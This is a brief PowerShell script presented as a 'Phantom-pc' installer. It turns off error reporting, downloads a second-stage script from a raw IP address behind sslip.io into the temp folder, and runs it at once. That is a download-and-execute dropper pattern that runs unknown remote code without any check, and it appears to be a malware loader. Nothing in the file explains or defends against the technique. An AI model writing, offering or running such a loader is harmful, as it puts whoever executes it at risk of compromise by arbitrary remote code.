# Phantom-pc installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Phantom-pc loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Phantom-pc.ps1' -OutFile $p
& $p
